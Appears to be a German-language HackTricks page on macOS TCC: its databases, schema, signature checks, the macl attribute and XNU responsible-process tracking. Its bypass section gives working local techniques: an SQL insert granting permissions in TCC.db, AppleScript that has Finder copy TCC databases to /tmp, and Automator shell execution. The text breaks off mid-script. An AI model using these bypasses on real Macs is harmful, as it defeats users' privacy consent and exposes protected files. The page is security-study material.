# macOS TCC

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>**Grundlegende Informationen**

**TCC (Transparenz, Einwilligung und Kontrolle)** ist ein Sicherheitsprotokoll, das die Berechtigungen von Anwendungen regelt. Seine Hauptaufgabe besteht darin, sensible Funktionen wie **Ortungsdienste, Kontakte, Fotos, Mikrofon, Kamera, Bedienungshilfen und vollständigen Festplattenzugriff** zu schützen. Indem TCC die ausdrückliche Zustimmung der Benutzer einfordert, bevor Apps Zugriff auf diese Elemente erhalten, stärkt es den Datenschutz und die Kontrolle der Benutzer über ihre Daten.

Benutzer kommen mit TCC in Berührung, wenn Anwendungen Zugriff auf geschützte Funktionen anfordern. Dies wird durch eine Abfrage angezeigt, über die Benutzer den **Zugriff erlauben oder verweigern** können. Darüber hinaus berücksichtigt TCC direkte Benutzeraktionen, etwa das **Ziehen und Ablegen von Dateien in einer Anwendung**, um den Zugriff auf bestimmte Dateien zu gewähren. So wird sichergestellt, dass Anwendungen nur auf ausdrücklich freigegebene Inhalte zugreifen können.

![Ein Beispiel für eine TCC-Abfrage](https://rainforest.engineering/images/posts/macos-tcc/tcc-prompt.png?1620047855)

**TCC** wird vom **Daemon** unter `/System/Library/PrivateFrameworks/TCC.framework/Support/tccd` verwaltet und in `/System/Library/LaunchDaemons/com.apple.tccd.system.plist` konfiguriert (dort wird der Mach-Dienst `com.apple.tccd.system` registriert).

Für jeden angemeldeten Benutzer läuft ein eigener **tccd im Benutzermodus** , definiert in `/System/Library/LaunchAgents/com.apple.tccd.plist`. Dieser registriert die Mach-Dienste `com.apple.tccd` und `com.apple.usernotifications.delegate.com.apple.tccd`.

Hier ist tccd zu sehen, einmal als Systemprozess und einmal als Benutzerprozess:

```bash
ps -ef | grep tcc
    0   374     1   0 Thu07PM ??         2:01.66 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd system
  501 63079     1   0  6:59PM ??         0:01.95 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd
```

**Berechtigungen** werden von der **übergeordneten Anwendung übernommen** und die Berechtigungen werden anhand der **Bundle-ID** und der **Entwickler-ID** **nachverfolgt** .

### <span class="translation-source-anchor" id="tcc-databases"></span>TCC-Datenbanken

Die Genehmigungen und Ablehnungen werden dann in einigen TCC-Datenbanken gespeichert:

- Die systemweite Datenbank unter **`/Library/Application Support/com.apple.TCC/TCC.db`** .
  - Diese Datenbank ist durch **SIP geschützt**; nur eine Umgehung von SIP kann in sie schreiben.
- Die TCC-Datenbank des Benutzers unter **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`** speichert benutzerspezifische Einstellungen.
  - Diese Datenbank ist geschützt; nur Prozesse mit weitreichenden TCC-Berechtigungen wie „Festplattenvollzugriff“ können in sie schreiben (sie ist jedoch nicht durch SIP geschützt).

> [!WARNING]
> Die vorherigen Datenbanken sind außerdem **durch TCC vor Lesezugriff geschützt**. Daher **können Sie Ihre reguläre TCC-Benutzerdatenbank nicht lesen** , es sei denn, der Zugriff erfolgt über einen TCC-berechtigten Prozess.
>
> Beachten Sie jedoch, dass ein Prozess mit diesen weitreichenden Berechtigungen (wie **FDA** oder **`kTCCServiceEndpointSecurityClient`**) in die TCC-Datenbank der Benutzer schreiben kann.

- Eine **dritte** TCC-Datenbank befindet sich unter **`/var/db/locationd/clients.plist`** . Sie enthält die Clients, denen der **Zugriff auf Ortungsdienste** gestattet ist.
- Unter **`/Library/Application Support/com.apple.TCC/REG.db`** werden registrierte TCC-Datenbankpfade gespeichert. Eine eingeschleuste Benutzerdatenbank wird möglicherweise abgelehnt, wenn sie nicht registriert ist; allein die Kenntnis dieses Pfads gewährt keinen Zugriff auf eine der beiden Datenbanken.<sup>[[6]](#references)</sup>
- **`/Library/Application Support/com.apple.TCC/MDMOverrides.plist`** enthält verwaltete Entscheidungen der Richtliniensteuerung für Datenschutzeinstellungen (PPPC). Prüfen Sie diese Datenbank, wenn einer App eine verwaltete Berechtigung erteilt wurde, die in den gewöhnlichen `access`-Einträgen fehlt.<sup>[[7]](#references)</sup>
- Die SIP-geschützte Datei **`/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist`** (aber für alle lesbar) ist eine Zulassungsliste von Anwendungen, die eine TCC-Ausnahme benötigen.

> [!TIP]
> Die TCC-Datenbank in **iOS** befindet sich unter **`/private/var/mobile/Library/TCC/TCC.db`**

> [!TIP]
> Die **Benutzeroberfläche des Mitteilungszentrums** kann **Änderungen an der TCC-Systemdatenbank vornehmen**:
>
> ```bash
> codesign -dv --entitlements :- /System/Library/PrivateFrameworks/TCC.framework/> Support/tccd
> [..]
> com.apple.private.tcc.manager
> com.apple.rootless.storage.TCC
> ```
>
> Benutzer können Regeln jedoch mit dem Befehlszeilenprogramm **`tccutil`** **zurücksetzen** ; eine dokumentierte Abfragefunktion gibt es nicht.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="query-the-databases"></span>Datenbanken abfragen

{{#tabs}}
{{#tab name="user DB"}}

```bash
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}

{{#tab name="system DB"}}

```bash
sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Get all FDA
sqlite> select service, client, auth_value, auth_reason from access where service = "kTCCServiceSystemPolicyAllFiles" and auth_value=2;

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}
{{#endtabs}}

> [!TIP]
> Durch Überprüfen beider Datenbanken können Sie feststellen, welche Berechtigungen eine App zugelassen oder verweigert hat oder noch nicht hat (sie wird danach fragen).

- **`service`** ist die Zeichenfolgendarstellung der TCC-**Berechtigung** .
- **`client`** ist die **Bundle-ID** oder der **Pfad zur Binärdatei** , für die die Berechtigungen gelten.
- **`client_type`** gibt an, ob es sich um eine Bundle-ID (0) oder einen absoluten Pfad (1) handelt.

<details>

<summary>Ausführung mit einem absoluten Pfad</summary>

Führen Sie einfach **`launctl load you_bin.plist`** aus, mit einer plist wie dieser:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <!-- Label for the job -->
    <key>Label</key>
    <string>com.example.yourbinary</string>

    <!-- The path to the executable -->
    <key>Program</key>
    <string>/path/to/binary</string>

    <!-- Arguments to pass to the executable (if any) -->
    <key>ProgramArguments</key>
    <array>
        <string>arg1</string>
        <string>arg2</string>
    </array>

    <!-- Run at load -->
    <key>RunAtLoad</key>
    <true/>

    <!-- Keep the job alive, restart if necessary -->
    <key>KeepAlive</key>
    <true/>

    <!-- Standard output and error paths (optional) -->
    <key>StandardOutPath</key>
    <string>/tmp/YourBinary.stdout</string>
    <key>StandardErrorPath</key>
    <string>/tmp/YourBinary.stderr</string>
</dict>
</plist>
```

</details>

- **`auth_value`** kann verschiedene Werte annehmen: denied (0), unknown (1), allowed (2) oder limited (3).
- **`auth_reason`** kann folgende Werte annehmen: Error (1), User Consent (2), User Set (3), System Set (4), Service Policy (5), MDM Policy (6), Override Policy (7), Missing usage string (8), Prompt Timeout (9), Preflight Unknown (10), Entitled (11), App Type Policy (12).
- Das Feld **csreq** gibt an, wie die auszuführende Binärdatei überprüft und mit TCC-Berechtigungen ausgestattet wird:

```bash
# Query to get cserq in printable hex
select service, client, hex(csreq) from access where auth_value=2;

# To decode it (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
BLOB="FADE0C000000003000000001000000060000000200000012636F6D2E6170706C652E5465726D696E616C000000000003"
echo "$BLOB" | xxd -r -p > terminal-csreq.bin
csreq -r- -t < terminal-csreq.bin

# To create a new one (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
REQ_STR=$(codesign -d -r- /Applications/Utilities/Terminal.app/ 2>&1 | awk -F ' => ' '/designated/{print $2}')
echo "$REQ_STR" | csreq -r- -b /tmp/csreq.bin
REQ_HEX=$(xxd -p /tmp/csreq.bin  | tr -d '\n')
echo "X'$REQ_HEX'"
```

- Weitere Informationen zu den **anderen Feldern** der Tabelle finden Sie in [**diesem Blogbeitrag**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive).<sup>[[1]](#references)</sup>

Sie können auch die **bereits erteilten Berechtigungen** für Apps in `System Preferences --> Security & Privacy --> Privacy --> Files and Folders` überprüfen.

> [!TIP]
> Benutzer können Regeln mit **`tccutil`** **zurücksetzen** , müssen die Datenbanken aber untersuchen, um erteilte Berechtigungen abzufragen.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="reset-tcc-permissions"></span>TCC-Berechtigungen zurücksetzen

```bash
# You can reset all the permissions given to an application with
tccutil reset All app.some.id

# Reset the permissions granted to all apps
tccutil reset All
```

#### <span class="translation-source-anchor" id="identify-apple-events-sender-and-target-grants"></span>Sender- und Zielberechtigungen für Apple Events ermitteln

Eine Automation-Berechtigung ist eine Entscheidung für einen **Sender und ein Ziel** , keine Berechtigung zur Steuerung jeder App. Wenn Sie Zugriff auf die Benutzerdatenbank haben, listen Sie die zugelassenen Sender-Ziel-Paare auf, bevor Sie die folgenden Abläufe für [Apple Events](macos-apple-events.md) oder den Finder ausprobieren. `csreq` identifiziert den Sender und `indirect_object_code_identity` identifiziert das Ziel; Dekodieren Sie jeden nicht-null Blob mit der oben beschriebenen Methode `csreq`.<sup>[[1]](#references)</sup>

```bash
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT client, indirect_object_identifier AS target, \
          hex(csreq) AS sender_req, \
          hex(indirect_object_code_identity) AS target_req \
   FROM access WHERE service='kTCCServiceAppleEvents' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="tcc-signature-checks"></span>TCC-Signaturprüfungen

Die TCC-**Datenbank** speichert die **Bundle-ID** der Anwendung, aber sie **speichert** auch **Informationen** zur **Signatur** , um **sicherzustellen** , dass die App, die eine Berechtigung anfordert, die richtige ist.

```bash
# From sqlite
sqlite> select service, client, hex(csreq) from access where auth_value=2;
#Get csreq

# From bash
echo FADE0C00000000CC000000010000000600000007000000060000000F0000000E000000000000000A2A864886F763640601090000000000000000000600000006000000060000000F0000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A364E33385657533542580000000000020000001572752E6B656570636F6465722E54656C656772616D000000 | xxd -r -p - > /tmp/telegram_csreq.bin
## Get signature checks
csreq -t -r /tmp/telegram_csreq.bin
(anchor apple generic and certificate leaf[field.1.2.840.113635.100.6.1.9] /* exists */ or anchor apple generic and certificate 1[field.1.2.840.113635.100.6.2.6] /* exists */ and certificate leaf[field.1.2.840.113635.100.6.1.13] /* exists */ and certificate leaf[subject.OU] = "6N38VWS5BX") and identifier "ru.keepcoder.Telegram"
```

> [!WARNING]
> Daher können andere Anwendungen mit demselben Namen und derselben Bundle-ID nicht auf Berechtigungen zugreifen, die anderen Apps gewährt wurden.

### <span class="translation-source-anchor" id="entitlements--tcc-permissions"></span>Berechtigungen und TCC-Freigaben

Eine TCC-Freigabe setzt die Einschränkungen der **App Sandbox** nicht außer Kraft. Ein sandboxed Kamera-Client benötigt `com.apple.security.device.camera`; Apple stellt diese Funktion auch Apps mit Hardened Runtime zur Verfügung. Keine der beiden Berechtigungen umgeht die separate Aufforderung zur Zustimmung durch den Benutzer. Betrachte die Sandbox-Berechtigung nicht als uneingeschränkte Voraussetzung für jeden Prozess außerhalb einer Sandbox. Wenn eine Anfrage fehlschlägt, überprüfe sowohl die Berechtigungen der ausführbaren Datei als auch die verantwortliche App.<sup>[[8]](#references)[[9]](#references)</sup>

Beachte, dass Berechtigungen plist-Dateien sind und Teil der Codesignatur. Sie werden in der Codesignatur durch spezielle Slots zusätzlich gehasht und können entweder vom Kernel-Code im Kernel oder vom User-Mode-Code mit `csops(#169)` oder `csops_audittoken(#170)` abgefragt werden.

Für den **Zugriff** von Apps auf **bestimmte Benutzerordner** wie `~/Desktop`, `~/Downloads` und `~/Documents` sie **benötigen** keine bestimmten **Berechtigungen.** Das System regelt den Zugriff transparent und **bittet den Benutzer** bei Bedarf darum.

- [https://newosxbook.com/ent.php](https://newosxbook.com/ent.php)

Apps von Apple **lösen keine Abfragen aus**. Sie enthalten **vorab gewährte Rechte** in ihrer Liste der **Berechtigungen** . Das bedeutet, dass sie **nie ein Popup anzeigen** **noch** erscheinen sie in keiner der **TCC-Datenbanken.** Zum Beispiel:

```bash
codesign -dv --entitlements :- /System/Applications/Calendar.app
[...]
<key>com.apple.private.tcc.allow</key>
<array>
    <string>kTCCServiceReminders</string>
    <string>kTCCServiceCalendar</string>
    <string>kTCCServiceAddressBook</string>
</array>
```

Dadurch wird verhindert, dass Kalender den Benutzer um Zugriff auf Erinnerungen, den Kalender und das Adressbuch bittet.

> [!TIP]
> Neben einigen offiziellen Dokumentationen zu Berechtigungen finden sich auch inoffizielle **interessante Informationen zu Berechtigungen unter** [**https://newosxbook.com/ent.jl**](https://newosxbook.com/ent.jl)

Einige TCC-Berechtigungen sind: kTCCServiceAppleEvents, kTCCServiceCalendar, kTCCServicePhotos ... Es gibt keine öffentliche Liste mit allen Berechtigungen, aber du kannst diese [**Liste bekannter Berechtigungen**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive#service) prüfen.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="sensitive-unprotected-places"></span>Sensible, ungeschützte Orte

- $HOME (selbst)
- $HOME/.ssh, $HOME/.aws usw.
- /tmp

### <span class="translation-source-anchor" id="user-intent--comapplemacl"></span>Benutzerabsicht / com.apple.macl

Wie bereits erwähnt, kann man **einer App Zugriff auf eine Datei gewähren, indem man sie per Drag-and-drop auf die App zieht\&**. Dieser Zugriff wird nicht in einer TCC-Datenbank festgehalten, sondern als **erweitertes** **Dateiattribut**. Dieses Attribut **speichert die UUID** der zugelassenen App:<sup>[[2]](#references)</sup>

```bash
xattr Desktop/private.txt
com.apple.macl

# Check extra access to the file
## Script from https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command
macl_read Desktop/private.txt
Filename,Header,App UUID
"Desktop/private.txt",0300,769FD8F1-90E0-3206-808C-A8947BEBD6C3

# Get the UUID of the app
otool -l /System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal| grep uuid
    uuid 769FD8F1-90E0-3206-808C-A8947BEBD6C3
```

> [!TIP]
> Interessanterweise wird das Attribut **`com.apple.macl`** von der **Sandbox** verwaltet, nicht von tccd.
>
> Beachte außerdem: Wenn du eine Datei, die die UUID einer App auf deinem Computer zulässt, auf einen anderen Computer verschiebst, erhält diese App dadurch keinen Zugriff, da dieselbe App dort eine andere UID hat.

Das erweiterte Attribut `com.apple.macl` **lässt sich nicht löschen** wie andere erweiterte Attribute, da es **durch SIP geschützt** ist. Wie [**in diesem Beitrag erläutert**](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/), lässt es sich jedoch deaktivieren, indem man die Datei **zippt** , sie **löscht** und **entzippt** .<sup>[[3]](#references)</sup>






## <span class="translation-source-anchor" id="xnu-responsible-process-mechanism"></span>XNU-Mechanismus für verantwortliche Prozesse

Unter macOS/iOS ist der Mechanismus für **verantwortliche Prozesse** eine wichtige Sicherheitsfunktion, die vom Framework **TCC (Transparency, Consent, and Control)** und anderen Sicherheitssystemen verwendet wird, um nachzuverfolgen, welcher Prozess letztlich für eine Aktion verantwortlich ist – auch über Prozessketten mit untergeordneten Prozessen hinweg.

Bei Berechtigungsprüfungen durch TCC (z. B. für Kamera, Mikrofon oder Standort) wird nicht immer der Prozess geprüft, der die Anfrage unmittelbar stellt. Stattdessen wird der **verantwortliche Prozess** geprüft – üblicherweise die GUI-Anwendung, die die Aktion ausgelöst hat, auch wenn die eigentliche Anfrage von einem Hilfsprozess oder Daemon stammt.

Um festzustellen, welche App einer Anfrage tatsächlich zugeordnet wird, können Sie während des Auslösens des geschützten Vorgangs die `AttributionChain`-Meldungen von TCC streamen. Das ist zuverlässiger, als dem Hilfsprogramm allein deshalb eine Berechtigung zu erteilen, weil es den API-Aufruf ausgeführt hat. Vergleichen Sie die gemeldete Identität mit der Bundle-ID oder dem Pfad und der Signaturanforderung in der entsprechenden Zeile `access`.<sup>[[10]](#references)</sup>

```bash
log stream --debug --predicate 'subsystem == "com.apple.TCC" AND eventMessage BEGINSWITH "AttributionChain"'
```

<details>
<summary>Wie der verantwortliche Prozess festgelegt wird</summary>

### <span class="translation-source-anchor" id="process-structure-fields"></span>Felder der Prozessstruktur

Jeder Prozess in XNU verwaltet zwei wichtige UUID-Kennungen:

```c
// From bsd/sys/proc_internal.h
struct proc {
    // ...
    pid_t   p_responsible_pid;          // PID of the responsible process
    uint8_t p_uuid[16];                 // UUID from LC_UUID load command (self)
    uint8_t p_responsible_uuid[16];     // UUID of pid responsible for this process
    // ...
};
```

- **`p_uuid`**: Die UUID des Prozesses selbst (aus dem Ladebefehl `LC_UUID` seiner Mach-O-Binärdatei)
- **`p_responsible_pid`**: Die PID des verantwortlichen Prozesses
- **`p_responsible_uuid`**: Die UUID des verantwortlichen Prozesses (bleibt auch nach Beendigung dieses Prozesses erhalten)

### <span class="translation-source-anchor" id="how-responsible-process-is-set"></span>Wie der verantwortliche Prozess festgelegt wird

1. **Während der Prozesserstellung (Fork)**

Wird ein neuer Prozess über `fork()` oder `posix_spawn()` erstellt, übernimmt er den verantwortlichen Prozess vom übergeordneten Prozess (der Systemaufruf `exec()` verwendet die vorhandene `proc`-Struktur erneut, daher wird dieser Schritt dort nicht wiederholt):

**Fundstelle**: `bsd/kern/kern_fork.c:1053`

```c
// In fork1_internal() - called during all process creation
proc_set_responsible_pid(child_proc, parent_proc->p_responsible_pid);
```

**Wichtige Punkte:**
- Untergeordnete Prozesse **übernehmen** die `p_responsible_pid` des übergeordneten Prozesses.
- Dadurch entsteht eine **Verantwortungskette** innerhalb der Prozesshierarchie.
- Der verantwortliche Prozess verweist in der Regel auf die ursprüngliche GUI-Anwendung.

2. **Die zentrale Funktion: `proc_set_responsible_pid()`**

**Speicherort**: `bsd/kern/kern_proc.c:4817-4831`

```c
void
proc_set_responsible_pid(proc_t target_proc, pid_t responsible_pid)
{
    target_proc->p_responsible_pid = responsible_pid;
    
    if (responsible_pid >= 0) {
        proc_t responsible_proc = proc_find(responsible_pid);
        if (responsible_proc != PROC_NULL) {
            // Copy the responsible process's UUID for persistent identification
            proc_getexecutableuuid(responsible_proc, 
                target_proc->p_responsible_uuid, 
                sizeof(target_proc->p_responsible_uuid));
            proc_rele(responsible_proc);
        }
    }
    return;
}
```

**Aufgabe dieser Funktion:**
1. **Legt die verantwortliche PID fest** im Zielprozess
2. **Sucht den verantwortlichen Prozess** mit `proc_find()` (erhöht den Referenzzähler)
3. **Kopiert die UUID** von `p_uuid` des verantwortlichen Prozesses nach `p_responsible_uuid` des Zielprozesses
4. **Gibt die Referenz frei** mit `proc_rele()` (verringert den Referenzzähler)

3. **Warum sowohl PID als auch UUID speichern?**

Der Ansatz mit doppelter Speicherung löst ein kritisches Problem:

| Feld | Zweck | Problem | Lösung |
|-------|---------|---------|----------|
| `p_responsible_pid` | Schnelles Auffinden des aktuellen Prozesses | Die PID kann nach dem Beenden eines Prozesses wiederverwendet werden | Wird zum Auffinden aktiver Prozesse verwendet |
| `p_responsible_uuid` | Dauerhafte Identifizierung | Bleibt nach Beendigung des Prozesses erhalten | Wird für Sicherheitsprüfungen und Audits verwendet |

**Das Problem**: Wenn der verantwortliche Prozess vor dem Kindprozess beendet wird, kann seine PID wiederverwendet und einem völlig anderen Prozess zugewiesen werden.

**Die Lösung**: Die UUID ist unveränderlich und identifiziert die verantwortliche Binärdatei eindeutig, auch nachdem der Prozess beendet wurde.

### <span class="translation-source-anchor" id="process-creation-flow"></span>Ablauf der Prozesserstellung

```
┌─────────────────────────────────────────────────────────────┐
│ Parent Process (e.g., Safari)                               │
│ p_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81              │
│ p_responsible_pid: 1234 (points to itself)                 │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
└─────────────────────┬───────────────────────────────────────┘
                      │
                      │ fork() / posix_spawn()
                      ▼
         ┌────────────────────────────┐
         │ kern_fork.c:fork1_internal │
         │                            │
         │ proc_set_responsible_pid(  │
         │   child_proc,              │
         │   parent->p_responsible_pid│
         │ );                         │
         └────────────┬───────────────┘
                      │
                      ▼
         ┌────────────────────────────┐
         │ proc_set_responsible_pid() │
         │                            │
         │ 1. Set p_responsible_pid   │
         │ 2. Find responsible proc   │
         │ 3. Copy UUID               │
         │ 4. Release reference       │
         └────────────┬───────────────┘
                      │
                      ▼
┌─────────────────────────────────────────────────────────────┐
│ Child Process (e.g., SafariHelper)                          │
│ p_uuid: B266C9DD-8E3F-4AAA-9F1E-71D2E3CDEF82              │
│ p_responsible_pid: 1234 (inherited from parent)            │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
│                     (copied from Safari)                    │
└─────────────────────────────────────────────────────────────┘
```

### <span class="translation-source-anchor" id="uuid-source-lc_uuid-load-command"></span>UUID-Quelle: LC_UUID-Ladebefehl

Die in `p_uuid` gespeicherte UUID stammt aus dem **`LC_UUID`-Ladebefehl der Mach-O-Datei**:

1. **Kompilierungszeit**

```bash
# When linking, the linker (ld) generates a unique UUID
$ ld -o myapp myapp.o
# Embedded in the Mach-O binary as LC_UUID load command
```

2. **Ausführungszeit**

**Speicherort**: `bsd/kern/mach_loader.c:2393-2413`

```c
static load_return_t
load_uuid(struct uuid_command *uulp, char *command_end, load_result_t *result)
{
    if ((uulp->cmdsize < sizeof(struct uuid_command)) ||
        (((char *)uulp + sizeof(struct uuid_command)) > command_end)) {
        return LOAD_BADMACHO;
    }

    // Extract UUID from LC_UUID load command
    memcpy(&result->uuid[0], &uulp->uuid[0], sizeof(result->uuid));
    return LOAD_SUCCESS;
}
```

3. **In der Prozessstruktur gespeichert**

**Speicherort**: `bsd/kern/kern_exec.c:2281`

```c
// After loading the Mach-O binary during exec()
proc_setexecutableuuid(p, &load_result.uuid[0]);
```

**Speicherort**: `bsd/kern/kern_proc.c:1912-1915`

```c
void
proc_setexecutableuuid(proc_t p, const unsigned char *uuid)
{
    memcpy(p->p_uuid, uuid, sizeof(p->p_uuid));
}
```
</details>


## <span class="translation-source-anchor" id="tcc-privesc--bypasses"></span>TCC-Rechteausweitung und -Umgehungen

### <span class="translation-source-anchor" id="insert-into-tcc"></span>In TCC einfügen

Wenn du irgendwann Schreibzugriff auf eine TCC-Datenbank erhältst, kannst du etwa Folgendes verwenden, um einen Eintrag hinzuzufügen (entferne die Kommentare):

<details>

<summary>Beispiel für das Einfügen in TCC</summary>

```sql
INSERT INTO access (
    service,
    client,
    client_type,
    auth_value,
    auth_reason,
    auth_version,
    csreq,
    policy_id,
    indirect_object_identifier_type,
    indirect_object_identifier,
    indirect_object_code_identity,
    flags,
    last_modified,
    pid,
    pid_version,
    boot_uuid,
    last_reminded
) VALUES (
    'kTCCServiceSystemPolicyDesktopFolder', -- service
    'com.googlecode.iterm2', -- client
    0, -- client_type (0 - bundle id)
    2, -- auth_value  (2 - allowed)
    3, -- auth_reason (3 - "User Set")
    1, -- auth_version (always 1)
    X'FADE0C00000000C40000000100000006000000060000000F0000000200000015636F6D2E676F6F676C65636F64652E697465726D32000000000000070000000E000000000000000A2A864886F7636406010900000000000000000006000000060000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A483756375859565137440000', -- csreq is a BLOB, set to NULL for now
    NULL, -- policy_id
    NULL, -- indirect_object_identifier_type
    'UNUSED', -- indirect_object_identifier - default value
    NULL, -- indirect_object_code_identity
    0, -- flags
    strftime('%s', 'now'), -- last_modified with default current timestamp
    NULL, -- assuming pid is an integer and optional
    NULL, -- assuming pid_version is an integer and optional
    'UNUSED', -- default value for boot_uuid
    strftime('%s', 'now') -- last_reminded with default current timestamp
);
```

</details>

### TCC-Payloads

Wenn du Zugriff auf eine App mit bestimmten TCC-Berechtigungen erhalten hast, findest du auf der folgenden Seite TCC-Payloads, mit denen du diese ausnutzen kannst:


{{#ref}}
macos-tcc-payloads.md
{{#endref}}

### Apple Events

Erfahre mehr über Apple Events unter:


{{#ref}}
macos-apple-events.md
{{#endref}}

### <span class="translation-source-anchor" id="automation-finder-to-fda"></span>Automation (Finder) bis FDA\*

Der TCC-Name der Berechtigung „Automation“ lautet: **`kTCCServiceAppleEvents`**\
Diese spezielle TCC-Berechtigung gibt außerdem die **Anwendung an, die verwaltet werden kann** (so berechtigt sie nicht dazu, alles zu verwalten).

**Finder** ist eine Anwendung, die **immer über FDA verfügt** (auch wenn dies in der Benutzeroberfläche nicht angezeigt wird). Wenn du also über **Automation** -Berechtigungen für Finder verfügst, kannst du diese missbrauchen, um **ihn bestimmte Aktionen ausführen zu lassen**.\
In diesem Fall benötigt deine App die Berechtigung **`kTCCServiceAppleEvents`** für **`com.apple.Finder`**.<sup>[[4]](#references)</sup>

{{#tabs}}
{{#tab name="Steal users TCC.db"}}

```applescript
# This AppleScript will copy the system TCC database into /tmp
osascript<<EOD
tell application "Finder"
    set homeFolder to path to home folder as string
    set sourceFile to (homeFolder & "Library:Application Support:com.apple.TCC:TCC.db") as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}

{{#tab name="Steal systems TCC.db"}}

```applescript
osascript<<EOD
tell application "Finder"
    set sourceFile to POSIX file "/Library/Application Support/com.apple.TCC/TCC.db" as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}
{{#endtabs}}

Eine gemeldete Schreibvariante besteht darin, Finder über einen Automation-Pfad zu Finder das **Benutzerverzeichnis `com.apple.TCC` umbenennen** zu lassen. Die Datenbank unter dem umbenannten Pfad wurde anschließend in ein Staging-Verzeichnis kopiert, dort geändert, zurückkopiert und schließlich der ursprüngliche Verzeichnisname wiederhergestellt. Der neue Eintrag `kTCCServiceAppleEvents` muss **sowohl** die sendende Binärdatei als auch Finder identifizieren, einschließlich ihrer Codeanforderungen; einem Sender ohne Angabe der Zielidentität die Berechtigung zu erteilen, ist nicht gleichwertig. Diese Technik ist pfadabhängig. Überprüfe sie daher auf der jeweiligen macOS-Version, statt davon auszugehen, dass Finder-Automation allein beliebige Schreibzugriffe auf die Datenbank ermöglicht.<sup>[[11]](#references)</sup>

> [!WARNING]
> Mit dieser Berechtigung kannst du **Finder auffordern, auf durch TCC geschützte Ordner zuzugreifen** und dir die Dateien zu übergeben. Soweit ich weiß, kannst du **Finder jedoch keinen beliebigen Code ausführen lassen** , um seinen FDA-Zugriff vollständig auszunutzen.
>
> Daher kannst du nicht den gesamten Funktionsumfang von FDA ausnutzen.

Dies ist die TCC-Abfrage, um Automation-Berechtigungen für Finder zu erhalten:

<figure><img src="../../../../images/image (27).png" alt="" width="244"><figcaption></figcaption></figure>

> [!CAUTION]
> Beachten Sie, dass die App **Automator** aufgrund der TCC-Berechtigung **`kTCCServiceAppleEvents`** jede App, etwa den Finder, **steuern kann**. Wenn Sie also über die Berechtigung verfügen, Automator zu steuern, können Sie mit einem Code wie dem folgenden auch den **Finder** steuern:

<details>

<summary>Eine Shell in Automator öffnen</summary>

```applescript
osascript<<EOD
set theScript to "touch /tmp/something"

tell application "Automator"
   set actionID to Automator action id "com.apple.RunShellScript"
   tell (make new workflow)
      add actionID to it
      tell last Automator action
         set value of setting "inputMethod" to 1
         set value of setting "COMMAND_STRING" to theScript
      end tell
      execute it
   end tell
   activate
end tell
EOD
# Once inside the shell you can use the previous code to make Finder copy the TCC databases for example and not TCC prompt will appear
```

</details>

Dasselbe gilt für die **App „Script-Editor“** : Sie kann den Finder steuern, aber mit AppleScript können Sie sie nicht dazu zwingen, ein Skript auszuführen.

### <span class="translation-source-anchor" id="automation-se-to-some-tcc"></span>Automatisierung (SE) für bestimmte TCC-Berechtigungen

**System Events kann Ordneraktionen erstellen, und Ordneraktionen können auf bestimmte TCC-Ordner zugreifen** (Schreibtisch, Dokumente und Downloads). Daher lässt sich ein Skript wie das folgende nutzen, um dieses Verhalten auszunutzen:

```bash
# Create script to execute with the action
cat > "/tmp/script.js" <<EOD
var app = Application.currentApplication();
app.includeStandardAdditions = true;
